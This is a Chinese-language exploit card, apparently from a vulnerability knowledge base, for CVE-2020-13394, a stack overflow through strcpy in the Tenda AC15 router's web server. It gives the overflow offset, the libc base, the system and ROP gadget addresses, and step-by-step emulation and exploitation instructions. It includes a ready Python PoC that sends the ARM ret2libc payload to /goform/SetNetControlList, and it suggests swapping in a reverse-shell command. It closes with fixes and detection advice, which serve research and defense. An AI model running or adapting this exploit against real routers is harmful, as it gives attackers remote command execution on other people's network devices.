---
id: binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop
title: Tenda AC15 httpd SetNetControlList list strcpy 栈溢出：偏移 0x260 + pop{r3,pc}/mov r0,sp;blx r3 调 system（CVE-2020-13394）
type: scenario
domain: binary
path: binary/pwn/stack
technique: tenda-ac15-setnetcontrollist-list-strcpy-arm-rop
tags:
- pwn
- stack-overflow
- arm
- router
- firmware
- tenda
- httpd
- rop
- ret2libc
- iot
cve:
- CVE-2020-13394
severity: critical
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-18'
affected_versions: Tenda AC6 V1.0 V15.03.05.19_multi_TD01、AC9 V1.0 V15.03.05.19(6318)_CN、AC9 V3.0 V15.03.06.42_multi、AC15 V1.0 V15.03.05.19_multi_TD01、AC18 V15.03.05.19(6318)_CN（原文 CVE 描述；复现固件 US_AC15V1.0BR_V15.03.05.19_multi_TD01）
verification:
  verified_by: verifier-V937
  verified_at: '2026-11-18T00:05:06+08:00'
  notes: 已对照原文及图01核对：CVE-2020-13394 与 /goform/SetNetControlList list strcpy 描述一致；formSetQosBand/sub_7DD20 栈布局[bp-260h]、0x260 偏移、gadget pop{r3,pc}+0x18298、mov r0,sp;blx r3+0x40cb8、system+0x5A270 与原文一致；图01断点 r0='echo hello'/r3=system 证实。affected_versions 按原文 CVE 描述设备/版本列表设置（星号排版伪影还原为下划线）。dedup 与既有 Tenda setMacFilterCfg(CVE-2018-18727) 等为不同 CVE/接口/函数/偏移，并列保留符合库内先例；dup-scan 无涉及。保护属性(No PIE/Canary)为补充分析，原文未明示 checksec
url: /docs/binary/pwn/stack/binary-pwn-stack-tenda-ac15-setnetcontrollist-list-strcpy-arm-rop/
draft: false
kb_aliases:
- CVE-2020-13394
- formSetQosBand 栈溢出
- SetNetControlList list 溢出
- Tenda AC15 /goform/SetNetControlList
- uClibc ARM ret2libc
---

## 一句话结论

Tenda AC15（V15.03.05.19）httpd 的 `POST /goform/SetNetControlList` 把 `list` 参数原样传进 `formSetQosBand → sub_7DD20`，按换行拆分后逐段 `strcpy` 到栈上 `dest`（`[bp-260h]`），无长度校验；ARM32 uClibc 的 httpd 无 PIE/Canary、仅 NX，用 libc 中 `pop {r3, pc}`（偏移 0x18298）与 `mov r0, sp; blx r3`（0x40cb8）构造 ret2libc，0x260 字节填满后即可让 `sp` 指向的命令字符串交给 `system` 执行（CVE-2020-13394）。

## 原理

- **Tenda web 框架入口**：httpd 用 `websFormDefine` 把 `/goform/<Name>` 映射到表单处理函数，`/goform/SetNetControlList` 即 `formSetQosBand`；处理函数用 `sub_2BA8C(request, "list", default)` 取表单字段。
- **溢出点**：`formSetQosBand` 把 `list` 交给 `sub_7DD20(list, "bandwidth.mode", 0xA)`；该函数内 `char dest; // [sp+5CCh] [bp-260h]`，循环用 `strchr(src, 0x0A)` 按换行切分，每段 `strcpy(&dest, src)`——`dest` 只有 0x100 字节的 memset，strcpy 无上限，超过 `bp-260h` 到 `bp` 的 0x260 字节即覆盖保存的返回地址。
- **保护与地基址**：`bin/httpd` 为 ARM 32-bit LSB、uClibc、No PIE、No Canary、NX enabled；qemu-user 下 libc 映射基址为 `0xf659c000`（qemu-system 下为 `0x76dab000`），`system` 偏移 `0x5A270`。
- **Gadget**：`pop {r3, pc}`（libc +0x18298）把栈上 `system` 地址弹入 r3、下一项弹入 pc；`mov r0, sp; blx r3`（+0x40cb8）令 r0 指向紧随 gadget 的命令字符串并调用 r3。栈布局 `填充 + pop_r3 + system + mov_r0_blx_r3 + cmd` 正好构成 `system(cmd)`。
- **为什么成立**：与同类路由器溢出一样，NX 只阻止执行栈上 shellcode；无 PIE/Canary 且 libc 基址固定，直接复用 libc 的 `system` 即可；qemu-user 无 ASLR，偏移可原样复用到同固件真机。

## 触发条件

- 目标为受影响 Tenda 固件（原文复现 US_AC15V1.0BR_V15.03.05.19_multi_TD01），Web 管理面可达。
- `/goform/SetNetControlList` 可访问；原文 PoC 携带 `Cookie: password=12345`（Tenda 管理密码 cookie，需与目标一致或已知）。
- 已知对应固件 `lib/libc.so.0` 的 `system` 偏移与 gadget 偏移，且基址与目标环境一致（qemu 或泄漏）。
- 分析环境可用 qemu-arm-static chroot 启动 httpd 并用 gdb-multiarch 附加。

## 利用步骤

1. 解包固件（binwalk），`file bin/httpd` 确认 ARM32/uClibc；`checksec` 确认 No PIE、No Canary、NX。
2. `cp $(which qemu-arm-static) ./qemu && sudo chroot ./ ./qemu ./bin/httpd` 启动模拟；需要动态调试时加 `-g 9999` 并用 gdb-multiarch `target remote`。
3. IDA 定位 `formSetQosBand`，确认 `sub_2BA8C(..., "list", ...)` 与 `sub_7DD20` 中 `strcpy(&dest, src)` 的栈布局。
4. 发送超长 `list` 观察崩溃，用 cyclic 定位偏移 0x260；`vmmap`/gdb 确认 libc 基址与 `system` 地址。
5. 构造 `payload = 'a'*0x260 + p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd`，POST 到 `/goform/SetNetControlList`，在 `blx r3` 处断点验证 r0 指向命令、r3 为 system。
6. 替换 cmd 为反弹/验证命令（如 `echo hello`、telnet 管道），确认命令执行。

## PoC

```python
import requests
from pwn import *

cmd = "echo hello"
# qemu-user 基址；qemu-system 时换成 0x76dab000
libc_base = 0xf659c000
system = libc_base + 0x5A270
mov_r0_ret_r3 = libc_base + 0x40cb8
pop_r3 = libc_base + 0x18298

payload = 'a' * 0x260
payload += p32(pop_r3) + p32(system) + p32(mov_r0_ret_r3) + cmd

url = "http://192.168.198.140/goform/SetNetControlList"
cookie = {"Cookie": "password=12345"}
data = {"list": payload}
requests.post(url, cookies=cookie, data=data)
```

原文在 qemu 用户级调试中于 `blx r3` 断点看到 `r0 → 'echo hello'`、`r3 = system`，证明 `system(cmd)` 被调用。

## 变体与关联

- 同固件同套路的另外三个 CVE：`[[binary-pwn-stack-tenda-ac15-setcfm-funcpara1-sprintf-arm-rop]]`（CVE-2020-13392，参数后有 `.list` 后缀需补分号）、`[[binary-pwn-stack-tenda-ac15-setspeedwan-speed-dir-sprintf-arm-rop]]`（CVE-2020-13391，偏移 35）、`[[binary-pwn-stack-tenda-ac15-addressnat-entrys-mitinterface-sprintf-arm-rop]]`（CVE-2020-13390，双参数 sprintf）。
- 同设备其他接口的栈溢出卡：SetFirewallCfg（CVE-2023-27021）、SetMacFilterCfg、r7webssecurityhandler；CVE-2018-16333 亦为 Tenda 系列。
- 边界：CVE-2020-13393、CVE-2020-13389 虽同批披露为"栈溢出"，原文分析实为堆溢出，不能套本卡模板。
- 关联：`[[code-analysis-reverse-firmware-arm32-qemu-user-chroot-patch-br0]]`（固件 qemu 模拟方法）。

## 检测与防御

- 固件/厂商视角：对 `websGetVar` 取到的表单值统一做长度上限校验，改用 `strncpy`/`snprintf`；开启 PIE/Stack Canary、减少固定基址 libc 的可利用性。
- 部署视角：关闭 WAN 侧管理面/远程管理，管理口令使用强密码，限制 80/443 仅内网可达；及时升级厂商修复固件。
- 检测：httpd 日志中出现超长 `list` 表单字段、`/goform/SetNetControlList` 异常 POST；设备侧异常 `system` 行为或外连反弹端口。
